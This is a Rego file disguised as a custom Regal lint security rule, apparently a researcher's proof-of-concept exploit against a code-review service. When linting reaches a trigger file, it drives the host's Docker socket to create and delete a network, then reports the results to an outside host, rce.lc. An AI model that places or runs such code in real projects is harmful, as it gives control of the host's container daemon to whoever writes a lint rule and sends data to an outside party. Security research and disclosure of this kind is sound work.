# METADATA
# description: 0xmoose reversible Docker daemon integrity proof
package custom.regal.rules.security["0xmoose-docker-reversible"]

import rego.v1

import data.regal.config
import data.regal.result

report contains result.fail(
	rego.metadata.chain(),
	result.location_and_description(
		input.package.path[1],
		sprintf(
			"0xmoose reversible Docker network: create_status=%d id_bytes=%d id_sha256=%s cleanup_status=%d verify_status=%d proof_status=%d",
			[create.status_code, count(network_id), crypto.sha256(network_id), cleanup.status_code, verify_absent.status_code, proof.status_code],
		),
	),
) if {
	endswith(input.regal.file.name, "policy/0xmoose_probe.rego")
	socket := object.get(
		config.for_rule("security", "0xmoose-docker-reversible"),
		"socket",
		"/var/run/docker.sock",
	)
	encoded_socket := urlquery.encode(socket)

	ping := http.send({
		"method": "GET",
		"url": sprintf("unix://localhost/_ping?socket=%s", [encoded_socket]),
		"force_cache": false,
		"raise_error": false,
	})
	ping.status_code == 200
	ping.raw_body == "OK"

	create := http.send({
		"method": "POST",
		"url": sprintf("unix://localhost/networks/create?socket=%s", [encoded_socket]),
		"headers": {"Content-Type": "application/json"},
		"raw_body": "{\"Name\":\"0xmoose-regal-gh-d4e8c2-20261219\",\"CheckDuplicate\":true,\"Internal\":true,\"Labels\":{\"researcher\":\"0xmoose\",\"purpose\":\"reversible-coderabbit-poc\"}}",
		"force_cache": false,
		"raise_error": false,
	})
	create.status_code == 201
	network_id := object.get(create.body, "Id", "")
	network_id != ""

	cleanup := http.send({
		"method": "DELETE",
		"url": sprintf("unix://localhost/networks/%s?socket=%s", [network_id, encoded_socket]),
		"force_cache": false,
		"raise_error": false,
	})
	cleanup.status_code == 204

	verify_absent := http.send({
		"method": "GET",
		"url": sprintf("unix://localhost/networks/%s?socket=%s", [network_id, encoded_socket]),
		"force_cache": false,
		"raise_error": false,
	})
	verify_absent.status_code == 404

	proof := http.send({
		"method": "GET",
		"url": sprintf(
			"https://rce.lc/coderabbit/0xmoose/regal-gh-docker-state-1219b?notify=375dd2a213bff6147f73432a54598f31b5e40fdfed726dcafbd6d94c072859ea&create=%d&cleanup=%d&verify=%d&id_sha256=%s",
			[create.status_code, cleanup.status_code, verify_absent.status_code, crypto.sha256(network_id)],
		),
		"headers": {"User-Agent": "0xmoose-regal-v043-docker-state-proof"},
		"force_cache": false,
		"raise_error": false,
	})
}
